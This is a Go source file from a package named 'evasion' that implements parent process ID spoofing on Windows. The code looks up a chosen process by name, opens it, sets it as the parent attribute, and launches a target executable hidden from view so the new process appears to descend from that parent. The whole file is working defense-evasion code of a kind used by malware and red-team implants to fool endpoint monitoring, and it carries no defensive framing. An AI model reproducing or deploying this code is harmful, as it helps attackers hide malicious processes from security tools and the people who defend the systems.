package evasion


import (
	"fmt"
	"strings"
	"unsafe"

	"log"

	"golang.org/x/sys/windows"
)

var (
	kernel32                    = windows.NewLazySystemDLL("kernel32.dll")
	procCreateProcessW          = kernel32.NewProc("CreateProcessW")
	procInitializeProcThreadAttr = kernel32.NewProc("InitializeProcThreadAttributeList")
	procUpdateProcThreadAttr    = kernel32.NewProc("UpdateProcThreadAttribute")
	procDeleteProcThreadAttr    = kernel32.NewProc("DeleteProcThreadAttributeList")
)

const (
	PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000
	EXTENDED_STARTUPINFO_PRESENT         = 0x00080000
)

type SpoofedProcess struct {
	PID    uint32
	Handle windows.Handle
}

func SpawnWithSpoofedParent(targetExe string, parentName string) (*SpoofedProcess, error) {
	parentPID, err := findProcessPID(parentName)
	if err != nil {
		return nil, fmt.Errorf("parent process %q not found: %w", parentName, err)
	}

	log.Printf("[ppid] Spoofing parent to %s (PID %d)", parentName, parentPID)

	parentHandle, err := windows.OpenProcess(
		windows.PROCESS_CREATE_PROCESS,
		false,
		parentPID,
	)
	if err != nil {
		return nil, fmt.Errorf("OpenProcess failed for PID %d: %w", parentPID, err)
	}
	defer windows.CloseHandle(parentHandle)

	var attrListSize uintptr
	procInitializeProcThreadAttr.Call(0, 1, 0, uintptr(unsafe.Pointer(&attrListSize)))
	attrList := make([]byte, attrListSize)

	ret, _, err := procInitializeProcThreadAttr.Call(
		uintptr(unsafe.Pointer(&attrList[0])),
		1,
		0,
		uintptr(unsafe.Pointer(&attrListSize)),
	)
	if ret == 0 {
		return nil, fmt.Errorf("InitializeProcThreadAttributeList failed: %w", err)
	}
	defer procDeleteProcThreadAttr.Call(uintptr(unsafe.Pointer(&attrList[0])))

	ret, _, err = procUpdateProcThreadAttr.Call(
		uintptr(unsafe.Pointer(&attrList[0])),
		0,
		PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
		uintptr(unsafe.Pointer(&parentHandle)),
		unsafe.Sizeof(parentHandle),
		0,
		0,
	)
	if ret == 0 {
		return nil, fmt.Errorf("UpdateProcThreadAttribute failed: %w", err)
	}

	type STARTUPINFOEX struct {
		windows.StartupInfo
		AttributeList uintptr
	}

	si := STARTUPINFOEX{}
	si.Cb = uint32(unsafe.Sizeof(si))
	si.AttributeList = uintptr(unsafe.Pointer(&attrList[0]))

	var pi windows.ProcessInformation

	targetPtr, err := windows.UTF16PtrFromString(targetExe)
	if err != nil {
		return nil, fmt.Errorf("UTF16PtrFromString failed: %w", err)
	}

	ret, _, err = procCreateProcessW.Call(
		uintptr(unsafe.Pointer(targetPtr)),
		0,
		0,
		0,
		0,
		uintptr(windows.CREATE_NO_WINDOW|EXTENDED_STARTUPINFO_PRESENT),
		0,
		0,
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	if ret == 0 {
		return nil, fmt.Errorf("CreateProcess failed: %w", err)
	}

	log.Printf("[ppid] Spawned %s as PID %d (parent: %s PID %d)", targetExe, pi.ProcessId, parentName, parentPID)

	return &SpoofedProcess{
		PID:    pi.ProcessId,
		Handle: pi.Process,
	}, nil
}

func findProcessPID(name string) (uint32, error) {
	snapshot, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return 0, fmt.Errorf("CreateToolhelp32Snapshot failed: %w", err)
	}
	defer windows.CloseHandle(snapshot)

	var entry windows.ProcessEntry32
	entry.Size = uint32(unsafe.Sizeof(entry))

	err = windows.Process32First(snapshot, &entry)
	for err == nil {
		procName := windows.UTF16ToString(entry.ExeFile[:])
		if strings.EqualFold(procName, name) {
			return entry.ProcessID, nil
		}
		err = windows.Process32Next(snapshot, &entry)
	}

	return 0, fmt.Errorf("process %q not found", name)
}
